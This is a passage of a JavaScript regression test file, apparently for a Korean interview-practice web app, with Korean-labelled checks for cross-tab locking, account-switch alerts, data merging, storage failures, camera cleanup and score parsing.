  { const held = []; const c = vm.createContext({ state: { currentUser: { id: 'u1' } }, Date, setTimeout, interviewInProgress: () => true,
      navigator: { locks: { request: (n) => { held.push(n); return new Promise(() => {}); }, query: async () => ({ held: held.map(name => ({ name })) }) } } });
    vm.runInContext(obj('IvLock') + '\nthis.I = IvLock;', c); const I = c.I;
    ok(await I.other() === false, '아무도 면접 중이 아니면 띄움');
    held.push('zp-iv-u1'); ok(await I.other() === true, '같은 계정 다른 창이 면접 중이면 띄우지 않음');
    held.length = 0; I.hold(); ok(held[0] === 'zp-iv-u1' && I._on && await I.other() === false, '면접하는 창은 잠금을 잡고, 자기 잠금은 다른 창으로 보지 않음');
    const c2 = vm.createContext({ state: { currentUser: { id: 'u1' } }, navigator: {} }); vm.runInContext(obj('IvLock') + '\nthis.I = IvLock;', c2); ok(c2.I.can() === false && await c2.I.other() === false, '잠금을 못 쓰는 브라우저는 예전 그대로');
    ok(fnSrc('  offer(opt){').includes('IvLock.other().then(b=>{ if(!b && state.currentUser && state.currentUser.id === u) this.offer({ lockChecked:true }); });') && fnSrc('function startDialogInterview(){').includes('IvLock.hold();'), '홈 안내는 잠금을 확인한 뒤, 면접 시작 때 잠금을 잡음');
  }
  console.log('[30] D 다른 계정으로 로그인되면 알림 (AuthWatch)');
  { let cb = null, sid = 'u2'; const sb = { auth: { onAuthStateChange: f => { cb = f; return { data: { subscription: {} } }; }, getSession: async () => ({ data: { session: sid ? { user: { id: sid } } : null } }) } };
    const c = vm.createContext({ sb, state: { currentUser: { id: 'u1' } }, setTimeout: (f) => f(), setInterval: () => 1, clearInterval() {}, console: { warn() {} }, Activity: {}, stopLiveRefresh() {}, interviewInProgress: () => false, document: { getElementById: () => null } });
    vm.runInContext(obj('AuthWatch') + '\nthis.A = AuthWatch;', c); const A = c.A; let ticks0 = 0; A.tick = () => { ticks0++; }; A.init();
    cb('SIGNED_IN', { user: { id: 'u1' } }); await ticks(); ok(!A.other && !A.lost, '같은 계정 로그인은 그대로');
    cb('SIGNED_IN', { user: { id: 'u2' } }); await ticks(); ok(A.other && A.lost && ticks0 > 0, '다른 창에서 다른 계정으로 로그인하면 띠를 띄움 (예전엔 앞 사람 화면으로 새 계정에 씀)');
    A.reset(); sid = 'u1'; cb('TOKEN_REFRESHED', { user: { id: 'u2' } }); await ticks(); ok(!A.other, '다시 확인해 보니 같은 계정이면 띄우지 않음');
    const mkB = () => { const tx = { innerHTML: '' }, go = { textContent: '' }; return { dataset: {}, tx, go, querySelector: s => (s === '.nb-tx' ? tx : go) }; };
    A.other = true; const b1 = mkB(); A.words(b1); ok(b1.tx.innerHTML.includes('다른 계정으로 로그인됐어요') && b1.go.textContent === '새로고침', "띠 글: '다른 계정으로 로그인됐어요' · 새로고침");
    A.other = false; const b2 = mkB(); A.words(b2); ok(b2.tx.innerHTML.includes('로그인이 끊겼어요') && b2.go.textContent === '다시 로그인', '끊긴 경우는 예전 글 그대로');
    ok(APP.includes("b.querySelector('#ab-go').onclick = ()=>this.other ? location.reload() : this.relogin();"), "다른 계정일 때 버튼은 새로고침 ('다시 로그인'은 새 계정까지 로그아웃시킴)");
  }
  console.log('[31] E·F 복습 뒤 질문 수·남은 복습 질문 (StartFlow)');
  { const store = {}; const el0 = { classList: { add() {}, remove() {}, contains: () => false } };
    const c = vm.createContext({ console, Object, Array, Set, String, JSON, Promise, state: { currentUser: { id: 'u1', note: '' }, historyRecords: [1] }, isAccessExpired: () => false, FIELDS: [{ id: 'f1' }], showToast() {},
      document: { getElementById: () => el0, querySelector: () => null }, PrepSync: { loaded: true }, localStorage: { getItem: k => store[k] || null, setItem: (k, v) => { store[k] = v; }, removeItem: k => { delete store[k]; } } });
    vm.runInContext(obj('StartFlow') + '\nthis.S = StartFlow;', c); const S = c.S; S.render = () => {}; S.exps = [];
    S.open(); S.s.qcount = 10;
    c.state.reviewOverride = [{ q: '한마디 받은 질문' }]; c.state.reviewLabel = '선생님이 한마디를 남긴 질문'; S.review();
    ok(S.s.review && S.s.review.list.length === 1 && S.s.qcount === 1 && S.s.qkeep === 10, '복습은 그 질문 수로');
    ok(c.state.reviewOverride == null && c.state.reviewLabel == null, '복습 질문은 준비 화면으로 옮긴 뒤 비움 (닫은 뒤 홈 버튼에 남지 않게)');
    S.open(); ok(S.s.qcount === 10 && !S.s.review, '그다음 보통 면접은 복습 전 질문 수(10)로 (예전엔 1문항)');
    c.state.reviewOverride = [{ q: 'a' }, { q: 'b' }]; S.review(); c.state.reviewOverride = [{ q: 'c' }]; S.review(); ok(S.s.qkeep === 10 && S.s.qcount === 1, '복습을 연달아 해도 복습 전 질문 수를 기억');
    S.reopen(); ok(!S.s.review && S.s.qcount === 10 && S.s.step === 1, "결과 '다시 연습'은 지난 복습 질문 없이 (질문 수도 되돌림)");
    ok(fnSrc('  devOpen(){').includes('if(s.review){ state.reviewOverride = s.review.list.map'), '시작할 때는 준비 화면의 복습 질문으로 채움 (그대로)');
  }
  console.log('[32] G 지난 기록에 방금 면접 영상·추천 질문이 섞이지 않음 (ResultView)');
  { const c = vm.createContext({ state: { histView: { id: 'r1' }, currentQ: 2 }, SelfCam: { has: () => true, clips: [{ url: 'blob:now' }, { url: 'blob:now2' }], face: () => ({ frames: 9 }) } });
    vm.runInContext('const RV = {' + fnSrc('  rec(){') + '\n' + fnSrc('  hasSelfCam(){').replace(/\s*\/\/[^\n]*$/, '') + '\n' + fnSrc('  dvMedia(i){') + '};\nthis.R = RV;', c); const R = c.R;
    ok(R.hasSelfCam() === false && R.dvMedia(0) === null, '지난 기록이면 이번 면접 녹화 영상을 쓰지 않음');
    c.state.histView = null; ok(R.hasSelfCam() === true && R.dvMedia(0) && R.dvMedia(0).url === 'blob:now', '방금 면접 결과에서는 그대로 보임');
    ok(APP.includes("f = (state.answerFace || [])[i] || ((!state.histView && typeof SelfCam !== 'undefined' && SelfCam.face)"), '표정 값도 지난 기록이면 이번 면접 것을 쓰지 않음');
    const orc = APP.slice(APP.indexOf('  async openRecord(id, fromList){'), APP.indexOf('  histOff(){'));
    ok(orc.includes('state.recoQuestions = [];'), "지난 기록 메뉴 '다음 추천 연습'에 방금 면접 추천 질문이 나오지 않음");
  }
  console.log('[33] H 이어서 연습: 카메라 끔·글로 답하기·녹화 끔·복습을 되살림 (InterviewDraft)');
  { const store = {}; const st = { currentUser: { id: 'u1' }, interviewMode: 'dialog', startTime: Date.now() - 60000, pausedMs: 0, selectedField: { id: 'f1', name: '분야' }, flTyped: true, camPref: false, recPref: false, imvPrefs: { cap: true, pip: false }, flReview: true, flowCtx: { review: true } };
    let camOff = false;
    const c = vm.createContext({ Date, JSON, Object, Math, String, state: st, ScriptDemo: { on: () => false }, FIELDS: [{ id: 'f1', name: '분야' }], REVIEW_FIELD: { id: 'review' }, CompanyData: {}, StartFlow: { camOff: () => camOff },
      localStorage: { getItem: k => (k in store ? store[k] : null), setItem: (k, v) => { store[k] = String(v); }, removeItem: k => { delete store[k]; } } });
    vm.runInContext(obj('InterviewDraft') + '\nthis.D = InterviewDraft;', c); const D = c.D;
    D.save({ asks: [{ answer: '답' }], questions: [{ q: '1' }, { q: '2' }], doneQ: 1 });
    Object.assign(st, { flTyped: false, camPref: undefined, recPref: undefined, imvPrefs: null, flReview: false, flowCtx: null });
    const d = D.load(); ok(d && d.prefs && d.prefs.typed === true && d.prefs.cam === false, '보관본에 준비에서 고른 것이 들어감');
    D.applyState(d); ok(st.flTyped === true && st.camPref === false && st.recPref === false && st.imvPrefs.cap === true && st.flReview === true, '되살리면 글로 답하기·카메라 끔·녹화 끔·자막·복습(몰입형) 그대로 (예전엔 카메라가 켜지고 말로 답하기)');
    const old = JSON.parse(JSON.stringify(d)); delete old.prefs; Object.assign(st, { flTyped: false, camPref: undefined, flReview: false }); camOff = true; D.applyState(old);
    ok(st.flTyped === false && st.camPref === false && st.flReview === true, "예전 보관본: 복습 여부는 flowCtx로, 이 기기 '카메라 끔' 기억은 지킴");
  }
  console.log('[34] I 날짜가 바뀌면 학생 홈을 다시 그림 (HomeDay) · 오늘의 질문');
  { let day = '2026-12-09', renders = 0, modal = null, busy = false; const home = { hidden: false };
    const c = vm.createContext({ console: { warn() {} }, state: { currentUser: { id: 'u1' } }, PracticeKit: { today: () => day }, renderDashboard: () => { renders++; }, interviewInProgress: () => busy,
      document: { querySelector: s => (s === '.screen.active' ? { id: 'screen-dashboard' } : modal), getElementById: () => home, addEventListener() {} }, window: { addEventListener() {} } });
    vm.runInContext(obj('HomeDay') + '\nthis.H = HomeDay;', c); const H = c.H;
    H.mark(); H.check(); ok(renders === 0, '날짜가 같으면 다시 그리지 않음');
    day = '2026-12-10'; modal = {}; H.check(); ok(renders === 0, '창이 열려 있으면 기다림');
    modal = null; busy = true; H.check(); ok(renders === 0, '면접 중이면 기다림');
    busy = false; home.hidden = true; H.check(); ok(renders === 0, '홈이 아닌 화면(성장 등)이면 기다림');
    home.hidden = false; H.check(); ok(renders === 1, '홈을 보고 있으면 다시 그림 (어제 마감 과제가 오늘 마감으로 남던 것)');
    H.check(); ok(renders === 1, '한 번만');
    ok(fnSrc('async function renderDashboard(){').includes('HomeDay.mark();'), '홈을 그릴 때 날짜를 적어 둠');
    const dq = APP.slice(APP.indexOf('const DailyQ = {'), APP.indexOf('const DailyQ = {') + 9000);
    ok(dq.includes('this.qDay = this.day();') && dq.includes('if(!this.q || this.qDay !== this.day()) await this.pick();'), '오늘의 질문: 날짜가 바뀌었으면 오늘 질문으로 (어제 질문을 오늘 날짜로 저장하던 것)');
  }
  console.log('[35] J 연습 준비 자료: 쓰기 직전에 서버 것을 다시 읽어 합침 (PrepSync.merge3)');
  { const store = {}, ups = []; let srvNow = null;
    const localStorage = { get length() { return Object.keys(store).length; }, key: i => Object.keys(store)[i], getItem: k => (k in store ? store[k] : null), setItem: (k, v) => { store[k] = String(v); } };
    const sb = { from: () => ({ select: () => ({ eq: () => ({ maybeSingle: () => Promise.resolve({ data: JSON.parse(JSON.stringify(srvNow)), error: null }) }) }), upsert: row => { ups.push(JSON.parse(JSON.stringify(row))); return Promise.resolve({ error: null }); } }) };
    const c = vm.createContext({ console: { warn() {} }, Date, Object, Array, Set, JSON, Promise, String, localStorage, sb, setTimeout, clearTimeout, state: { currentUser: { id: 'u1' } }, StartFlow: { exps: [], s: null } });
    vm.runInContext(obj('PrepSync') + '\nthis.P = PrepSync;', c); const P = c.P;
    srvNow = { experiences: [{ id: 's1', text: '동아리' }, { id: 's2', text: '봉사' }], prep: { a: { q1: { memo: '메모1' } } }, profile: { grade: '1', dept: '경영학과' } };
    await P.pull(); ok(P.ok && c.StartFlow.exps.length === 2, '아침에 읽음');
    // 그사이 다른 기기: 경험 s3 더함 · s1 지움 · 학년 2로 · 질문 q2 메모
    srvNow = { experiences: [{ id: 's2', text: '봉사' }, { id: 's3', text: '인턴' }], prep: { a: { q1: { memo: '메모1' }, q2: { memo: '다른 기기 메모' } } }, profile: { grade: '2', dept: '경영학과' } };
    // 이 창: s2 지움 · e1 더함 · 학과 고침 · q1 메모 고침
    c.StartFlow.exps = c.StartFlow.exps.filter(e => e.id !== 's2').concat([{ id: 'e1', text: '새 경험' }]); P.profile = Object.assign({}, P.profile, { dept: '심리학과' });
    store['zp_prep_u1_a'] = JSON.stringify({ q1: { memo: '고친 메모' } }); P.mem['zp_prep_u1_a'] = { q1: { memo: '고친 메모' } };   // PrepRoom.save처럼 메모리에도
    const r = await P.flush(); const up = ups[ups.length - 1];
    ok(r.ok && up.experiences.map(e => e.id).join() === 'e1,s3', '다른 기기에서 더한 경험(s3)은 넣고, 이 창에서 지운 것(s2)·다른 기기에서 지운 것(s1)은 빼고 (예전엔 s1,e1로 덮어 s3이 사라짐)');
    ok(up.profile.grade === '2' && up.profile.dept === '심리학과', '프로필: 이 창에서 고친 학과는 이 창 값, 안 고친 학년은 다른 기기 값 (예전엔 학년이 1로 되돌아감)');
    ok(up.prep.a.q1.memo === '고친 메모' && up.prep.a.q2 && up.prep.a.q2.memo === '다른 기기 메모', '연습 메모는 질문마다 합침');
    srvNow = { experiences: up.experiences, prep: up.prep, profile: up.profile }; c.StartFlow.exps.push({ id: 'e2', text: '또' }); await P.flush(); ok(ups[ups.length - 1].experiences.map(e => e.id).join() === 'e1,s3,e2', '쓴 뒤에는 쓴 것이 새 기준 (방금 더한 것 그대로)');
    ok(/PrepSync\.base = null;/.test(fnSrc('function userScopeReset(')), '계정이 바뀌면 기준도 비움');
  }
  console.log('[36] 다섯째 훑어보기: 저장 공간이 가득 찼거나 막혔을 때 연습 메모 (PrepSync.mem·PrepRoom)');
  { const mk = (mode) => { const store = {}, ups = []; let srvNow = null, toasts = [];
      const localStorage = { get length() { if (mode === 'blocked') throw new Error('SecurityError'); return Object.keys(store).length; }, key: i => Object.keys(store)[i],
        getItem: k => { if (mode === 'blocked') throw new Error('SecurityError'); return k in store ? store[k] : null; },
        setItem: (k, v) => { if (mode) { const e = new Error('QuotaExceededError'); e.name = 'QuotaExceededError'; throw e; } store[k] = String(v); } };
      const sb = { from: () => ({ select: () => ({ eq: () => ({ maybeSingle: () => Promise.resolve({ data: JSON.parse(JSON.stringify(srvNow)), error: null }) }) }), upsert: row => { ups.push(JSON.parse(JSON.stringify(row))); return Promise.resolve({ error: null }); } }) };
      const c = vm.createContext({ console: { warn() {} }, Date, Object, Array, Set, JSON, Promise, String, localStorage, sb, setTimeout: () => 0, clearTimeout() {}, showToast: t => toasts.push(t), state: { currentUser: { id: 'u1' } }, StartFlow: { exps: [], s: null } });
      vm.runInContext(obj('PrepSync') + '\n' + obj('PrepRoom') + '\nthis.P = PrepSync; this.R = PrepRoom;', c);
      return { c, P: c.P, R: c.R, ups, toasts, set: d => { srvNow = d; } }; };
    const srv = { experiences: [{ id: 's1', text: '동아리' }], prep: { major: { q1: { memo: '다른 기기 메모' } }, co1: { q9: { done: true } } }, profile: {} };
    for (const mode of ['full', 'blocked']) {
      const { P, R, ups, toasts, set } = mk(mode); set(srv); await P.pull();
      R.key = 'zp_prep_u1_major'; ok(R.load().q1 && R.load().q1.memo === '다른 기기 메모', mode + ': 서버 메모가 이 기기에 못 써도 보임');
      const d = R.load(); d.q2 = { memo: '방금 쓴 메모' }; R.save(d); ok(R.load().q2 && R.load().q2.memo === '방금 쓴 메모', mode + ': 방금 쓴 메모가 사라지지 않음 (예전엔 다시 읽으면 없어짐)');
      if (mode === 'full') ok(toasts.length === 1 && /저장 공간이 가득/.test(toasts[0]), '가득 차면 한 번만 알림');
      const r = await P.flush(); const up = ups[ups.length - 1];
      ok(r.ok && up.prep.major.q1.memo === '다른 기기 메모' && up.prep.major.q2.memo === '방금 쓴 메모' && up.prep.co1 && up.prep.co1.q9.done, mode + ': 서버에 보낼 때 서버 메모를 지우지 않음 (예전엔 빈 메모로 서버 것을 통째로 덮어씀)');
    }
    ok(/PrepSync\.mem = \{\}; PrepSync\._srvPrep = null;/.test(fnSrc('function userScopeReset(')), '계정이 바뀌면 메모리 메모도 비움');
  }
  console.log('[37] 글자 단위 자르기 (cutChars) · PDF NUL 글자');
  { const c = vm.createContext({ String, Array }); vm.runInContext(L.find(l => l.startsWith('function cutChars(')) + '\nthis.f = cutChars;', c);
    const s = '가'.repeat(39) + '😀끝'; const cut = c.f(s, 40), old = s.slice(0, 40);
    const lone = t => /[\uD800-\uDBFF](?![\uDC00-\uDFFF])|(?<![\uD800-\uDBFF])[\uDC00-\uDFFF]/.test(t);
    ok(lone(old) && !lone(cut) && cut.endsWith('😀'), '이모지가 경계에 걸려도 반쪽이 남지 않음 (예전 .slice는 반쪽 — DB가 기록 저장을 거절)');
    ok(c.f('짧은 글', 40) === '짧은 글' && c.f(null, 5) === '', '짧은 글·빈 값은 그대로');
    ok(APP.includes("cutChars(x.paren, 40)") && APP.includes("cutChars(x.extra[0].replace(") && APP.includes("draft: cutChars(v.rw ? v.rw.rewrite : this.draft(), 1500)"), '이력서 꼬리질문·경험 정리 글을 글자 단위로 자름');
    ok(APP.includes("let t = String(raw || '').replace(/[\\r\\u0000]/g, '')"), '서류 글에서 NUL 글자를 지움');
  }
  console.log('[38] 공지 끝나는 날 · 답변 노트 저장 표시 · 한글 조합 중 Enter');
  ok(fnSrc('  async addNotice(){').includes("if(e && e < TaskCalc.ymd()) return showToast('끝나는 날이 오늘보다 앞이에요."), '지난 날짜로 공지를 올리지 않음 (올리자마자 기간 끝이던 것)');
  { const c = vm.createContext({ JSON, localStorage: { setItem() { throw new Error('QuotaExceededError'); } } }); vm.runInContext('const P = {' + L.find(l => l.startsWith('  _saveLocal(){')) + '\n _lk(){ return "k"; }, map: new Map() }; this.P = P;', c);
    c.P._saveLocal(); ok(c.P._lsOk === false, '이 기기에 못 쓰면 표시해 둠');
    ok(APP.includes("st.textContent = ok ? '저장됨' : this._lsOk === false ? '저장하지 못했어요 — 연결을 확인해 주세요' : '이 기기에 저장됨';"), "서버·기기 둘 다 못 쓰면 '이 기기에 저장됨' 대신 '저장하지 못했어요'"); }
  ok(APP.includes("box.querySelectorAll('.mp-pf-ed input').forEach(i=>i.addEventListener('keydown', e=>{ if(e.isComposing || e.keyCode === 229) return;"), '마이페이지 학년·학과 칸: 한글 조합 중 Enter는 거름');
  console.log('[39] 토론: AI 답을 기다리는 사이 화면을 떠나면 늦게 온 답을 쓰지 않음');
  { const d = deferred(); let spoke = 0, results = 0; const els = { 'pk-ans': { value: '저는 이 주제에 찬성합니다. 왜냐하면 이유가 있습니다.' }, 'dbt-next': { disabled: false, textContent: '' } };
    const c = vm.createContext({ console, Promise, document: { getElementById: id => els[id] || null }, showToast() {}, PracticeKit: { stopMic() {} }, errText: e => String(e), friendlyErr: e => String(e) });
    vm.runInContext(obj('Debate') + '\nthis.D = Debate;', c); const D = c.D;
    D.s = { kind: 'debate', rounds: [] }; D.stopTimer = function () { this._rseq = (this._rseq || 0) + 1; }; D.ask = () => d.p; D.speak = () => { spoke++; }; D.result = () => { results++; };
    const p = D.submit(1); D.stopTimer(); d.res({ rebut: '반론' }); await p;
    ok(spoke === 0 && !D._sub, '닫은 뒤 온 반론은 그리지도 읽지도 않음 (예전엔 숨은 화면에 그리고 마이크를 켬)');
    const d2 = deferred(); D.ask = () => d2.p; const p2 = D.submit(1); d2.res({ rebut: '반론' }); await p2; ok(spoke === 1, '그대로 있으면 예전처럼 이어 감');
    ok(/const my0 = this\._rseq;/.test(APP) && APP.includes("if(this.s !== s || s.rounds.length || my0 !== this._rseq) return;"), '토의 첫 의견을 기다리다 주제 고르기로 가면 버린 주제가 다시 뜨지 않음');
    ok(fnSrc('  pickView(){').includes('PracticeKit.stopMic();'), '주제 고르기로 가면 마이크도 끔');
  }
  console.log('[40] 늦게 온 결과가 새로 연 창을 덮지 않음 (AI가 고친 답변 · 기관 한 장 요약)');
  { const rw = APP.slice(APP.indexOf('  async openRewrite(k){'), APP.indexOf('  rwErr(msg){'));
    ok(rw.includes('const tk = this._rwTk = (this._rwTk || 0) + 1, rwErr = m=>{ if(tk === this._rwTk) this.rwErr(m); };') && rw.includes('if(tk !== this._rwTk) return;') && !rw.includes('this.rwErr(\''), 'AI가 고친 답변: 마지막에 연 질문만 그림 (오류 글도)');
    const os = APP.slice(APP.indexOf('const OrgSheet = {'), APP.indexOf('const OrgSheet = {') + 6000);
    ok(os.includes("if(tk !== this._tk || !b || !f) return;") && os.includes("if(tk !== this._tk || !b.isConnected) return;"), '기관 한 장 요약: 닫았거나 다른 기관을 열었으면 그리지 않음 (예전엔 오류·앞 기관 내용)');
  }
  console.log('[41] 10분 마무리: 다음 질문 버튼 두 번 눌림');
  { const runs = []; const c = vm.createContext({ Date, document: { getElementById: () => ({ value: ' 답 ' }) } });
    vm.runInContext(obj('Finish10') + '\nthis.F = Finish10;', c); const F = c.F;
    F.s = { i: 0, qs: [1, 2, 3], ans: [] }; F.stop = () => {}; F.run = i => { runs.push(i); F.s.i = i; F._runAt = Date.now(); };
    F._runAt = Date.now() - 5000; F.next(); F.next(); ok(runs.join() === '1' && F.s.ans[1] === undefined, '같은 자리에 다시 그려진 버튼의 두 번째 클릭은 거름 (예전엔 다음 질문이 빈 답으로 넘어감)');
    F._runAt = Date.now() - 1000; F.next(); ok(runs.join() === '1,2', '조금 뒤 누르면 그대로 다음 질문');
  }
  console.log('[42] 카메라·마이크가 켜진 채 남지 않음 (친구와 함께 · 로그인 화면 마이크 점검)');
  ok(APP.includes("if(!st || tk !== this._oTk){ try{ if(m.stream) m.stream.getTracks().forEach(t=>t.stop()); }catch(_){} return; }"), "친구와 함께: 카메라가 켜지기 전 '끝내기'·다시 열기면 받은 카메라·마이크를 끔");
  ok(fnSrc('async function precheckMic(').includes("if(!document.getElementById('modal-precheck').classList.contains('active')){ try{ stream.getTracks().forEach(t=>t.stop()); }catch(_){}"), '마이크 점검: 권한을 묻는 사이 창을 닫았으면 마이크를 끔');
  console.log('[43] 공용 PC: 학교 관리 학생 상세 Esc 듣기·학교 자료를 계정이 바뀌면 지움');
  ok(fnSrc('function userScopeReset(').includes("School.closeStudent(); School.d = null; School.sel = null;"), '계정이 바뀌면 학생 상세를 닫고(Esc 듣기 뗌) 학교 자료를 비움');
  console.log('[44] 관리자 기록 그래프: 지워진 칸을 계속 지켜보지 않음 (ScoreChart)');
  { const watched = new Set(); class RO { constructor() {} observe(el) { watched.add(el); } unobserve(el) { watched.delete(el); } }
    const mkEl = () => ({ isConnected: true }); let els = [mkEl(), mkEl()];
    const c = vm.createContext({ ResizeObserver: RO, document: { querySelectorAll: () => els } }); vm.runInContext(obj('ScoreChart') + '\nthis.S = ScoreChart;', c); const S = c.S; S.draw = () => {};
    S.observe(); els.forEach(e => { e.isConnected = false; }); els = [mkEl(), mkEl()]; S.observe(); els.forEach(e => { e.isConnected = false; }); els = [mkEl()]; S.observe();
    ok(watched.size === 1, '목록을 세 번 다시 그려도 지켜보는 칸은 지금 화면 것만 (예전엔 5개로 쌓임)');
  }
  console.log('[45] L 몰입형 내 화면 보기: 다음 면접에 켜짐 표시가 남지 않음 (Imv.begin)');
  { const bg = APP.slice(APP.indexOf('const Imv = {'), APP.indexOf('const Imv = {') + 200000); const i = bg.indexOf('    this.pipOn = false;'), j = bg.indexOf("['#imv-cap', '#imv-mine', '#imv-pip',");
    ok(i > 0 && j > i && bg.slice(i, j).includes("this.capOn = false; this.mineOn = false;"), "면접 시작 때 '내 화면'을 숨기면서 켜짐 표시도 되돌림 (준비에서 켠 경우 카운트다운 뒤 다시 켬)");
    ok(APP.includes("if(state.imvPrefs && state.imvPrefs.pip && !this.pipOn){ try{ this.togglePip(); }catch(_){} }"), '준비 화면에서 켠 내 화면은 그대로 켜짐');
  }
  console.log('[46] M 카메라 켜기가 겹쳐도 앞 카메라가 남지 않음 (startCamPreview·startCamera)');
  { const mkStream = (log, name) => ({ name, stopped: false, getTracks() { return [{ stop: () => { this.stopped = true; log.push('stop ' + name); } }]; }, getVideoTracks() { return [{ readyState: 'live', getSettings: () => ({}) }]; } });
    // 장치 점검 미리보기
    { const log = [], pend = []; const el = { classList: { add() {}, remove() {}, contains: () => true }, style: {}, textContent: '', srcObject: null }; const chk = { checked: true };
      const c = vm.createContext({ console: { warn() {} }, navigator: { mediaDevices: { getUserMedia() {} } }, setupCam: { stream: null }, setCamPill() {}, refreshDeviceSelects() {},
        document: { getElementById: id => (id === 'switch-cam' ? chk : el) }, DevicePref: { video: () => { const d = deferred(); pend.push(d); return d.p; } } });
      vm.runInContext(fnSrc('async function startCamPreview(){') + '\n' + L.find(l => l.startsWith('function stopCamPreview(){')) + '\nthis.start = startCamPreview; this.stop = stopCamPreview;', c);
      const a = c.start(), b = c.start(); const sA = mkStream(log, 'A'), sB = mkStream(log, 'B'); pend[0].res(sA); pend[1].res(sB); await a; await b;
      ok(sA.stopped && !sB.stopped && c.setupCam.stream === sB, '1초 안에 두 번 켜면 먼저 연 카메라는 끄고 나중 것만 씀 (예전엔 앞 것이 켜진 채 남음)');
      const d2 = c.start(); c.stop(); const sC = mkStream(log, 'C'); pend[2].res(sC); await d2; ok(sC.stopped && c.setupCam.stream === null, '켜는 사이 미리보기를 닫으면 받은 카메라를 끔');
    }
    // 면접 화면 카메라
    { const log = [], pend = []; const el = () => ({ style: {}, textContent: '', srcObject: null, play: () => Promise.resolve() });
      const els = { 'cam-video': el(), 'cam-fallback-icon': el(), 'cam-preview-label': el() }; const st = { camOn: true, cameraStream: null };
      const c = vm.createContext({ state: st, navigator: { mediaDevices: { getUserMedia() {} } }, document: { getElementById: id => els[id] || el() }, DevicePref: { video: () => { const d = deferred(); pend.push(d); return d.p; } } });
      vm.runInContext(fnSrc('async function startCamera(){') + '\n' + fnSrc('function stopCamera(){') + '\nthis.start = startCamera; this.stop = stopCamera;', c);
      const a = c.start(); c.stop(); st.camOn = true; const b = c.start(); const sA = mkStream(log, 'A'), sB = mkStream(log, 'B'); pend[0].res(sA); pend[1].res(sB); await a; await b;
      ok(sA.stopped && !sB.stopped && st.cameraStream === sB, '면접 중 빨리 껐다 켜면 먼저 연 카메라는 끄고 나중 것만 (예전엔 앞 것이 꺼지지 않음)');
      const d3 = (st.cameraStream = null, c.start()); c.stop(); const sC = mkStream(log, 'C'); pend[2].res(sC); await d3;
      ok(sC.stopped && st.cameraStream === null, '켜는 사이 면접을 마치면(stopCamera) 받은 카메라를 끔 — camOn이 켜져 있어도');
      const d4 = c.start(); const sD = mkStream(log, 'D'); pend[3].res(sD); await d4; ok(!sD.stopped && st.cameraStream === sD, '평소처럼 한 번 켜면 그대로 켜짐');
    }
  }
  console.log('[47] N 면접 기록 저장 직전 깨진 글자만 지움 (cleanSaveText)');
  { const c = vm.createContext({}); vm.runInContext(fnSrc('function cleanSaveText(v){') + '\nthis.f = cleanSaveText;', c);
    const half = '😀'.slice(0, 1); const r = vm.runInContext('this.f({ rec: { field_name: "분야", nonverbal: { items: [{ note: "웃음' + '\\uD83D' + '" }] } }, answers: [{ question_text: "질문\\u0000", answer_text: "답😀끝", score: 70, feedback: null }] })', c);
    ok(r.answers[0].question_text === '질문' && r.answers[0].answer_text === '답😀끝' && r.rec.nonverbal.items[0].note === '웃음' && r.answers[0].score === 70 && r.answers[0].feedback === null, '반쪽 이모지·NUL만 지우고 온전한 이모지·숫자·빈 값은 그대로');
    void half;
    const so = fnSrc('async function savePayloadOnce(p, isRetry){'); ok(so.includes('p.rec = cleanSaveText(p.rec); p.answers = cleanSaveText(p.answers);'), '저장할 때마다(보관함에 있던 예전 것도) 지움');
  }
  console.log('[48] O 질문을 불러오는 사이 입장을 두 번 눌러도 면접은 한 번 (bankReadyOr)');
  { const d = deferred(); let runs = 0, loads = 0; const c = vm.createContext({ state: { selectedField: { id: 'f1' } }, showToast() {}, QuestionBank: { loaded: false, load: () => { loads++; return d.p; } } });
    vm.runInContext(fnSrc('function bankReadyOr(retry){') + '\nthis.f = bankReadyOr;', c);
    const go = () => { if (!c.f(go)) return; runs++; };
    go(); go(); go(); c.QuestionBank.loaded = true; d.res(true); await ticks();
    ok(runs === 1 && loads === 1, '세 번 눌러도 받은 뒤 면접은 한 번 시작 (예전엔 누른 만큼)');
  }
  console.log('[49] P 면접 준비: 한글 조합 중 Enter는 거름');
  ok((APP.match(/e\.isComposing \|\| e\.keyCode === 229\) return;/g) || []).length >= 4 && APP.includes("et.addEventListener('keydown', e=>{ if(e.isComposing || e.keyCode === 229) return; if(e.key === 'Enter'){ e.preventDefault(); this.pageAct('save'); }") && APP.includes("inp.addEventListener('keydown', e=>{ if(e.isComposing || e.keyCode === 229) return; if(ul.hidden || !hits.length) return;"), '경험 칸 두 곳·기관 고르기·마이페이지 칸');
  console.log('[50] 실력 변화: 예전 5점 기록도 100점으로 맞춰 읽음 (Growth.parseAxes)');
  { const c = vm.createContext({ Rubric: { AXIS_LABELS: { content: '내용', structure: '구조', detail: '구체성', length: '분량', attitude: '태도·언어', delivery: '전달력' } } });
    vm.runInContext(obj('Growth') + '\nthis.G = Growth;', c);
    const o = c.G.parseAxes('좋아요\n[리포트 B · 내용 4 · 구조 3 · 구체성 2 · 분량 3 · 태도·언어 4]\n[전달력 70점]');
    ok(o.content === 80 && o.structure === 60 && o.attitude === 80 && o.delivery === 70, '예전 5점 기록은 ×20, 전달력은 그대로 (예전엔 "처음 4점 → 최근 78점")');
    const n = c.G.parseAxes('[리포트 A · 내용 78 · 구조 64 · 구체성 70 · 분량 80 · 태도·언어 90]'); ok(n.content === 78 && n.attitude === 90, '100점 기록은 그대로');
  }
  console.log('[51] 실력 변화: 답변을 못 읽은 것을 "항목 점수 없음"으로 기억하지 않음 (GrowthData.axesFor)');
  { let fail = true, calls = 0; const c = vm.createContext({ console: { warn() {} }, Math, Object, Array, Number, String,
      sb: { from: () => ({ select: () => ({ in() { return this; }, order() { return this; } }) }) },
      sbAllIn: async () => { calls++; return fail ? { data: null, error: { message: 'Failed to fetch' } } : { data: [{ record_id: 'r1', kind: 'main', feedback: '[리포트 A · 내용 80 · 구조 60]' }], error: null }; },
      nvScore: () => null, Rubric: { AXIS_LABELS: {} } });
    vm.runInContext(obj('Growth') + '\n' + fnSrc('function axesFromFeedback(fb){') + '\nconst GW_AXES = ["내용","구조","구체성","분량","태도·언어","전달력","표정·시선"];\n' + obj('GrowthData') + '\nthis.D = GrowthData;', c);
    const a = await c.D.axesFor([{ id: 'r1' }]); ok(!Object.keys(a[0].axes).length && !c.D.cache.r1, '못 읽으면 빈 결과를 돌려주되 기억하지 않음');
    fail = false; const b = await c.D.axesFor([{ id: 'r1' }]); ok(calls === 2 && b[0].axes['내용'] === 80 && c.D.cache.r1, '다음에 다시 읽어 항목 점수가 보임 (예전엔 새로고침 전까지 계속 비어 보임)');
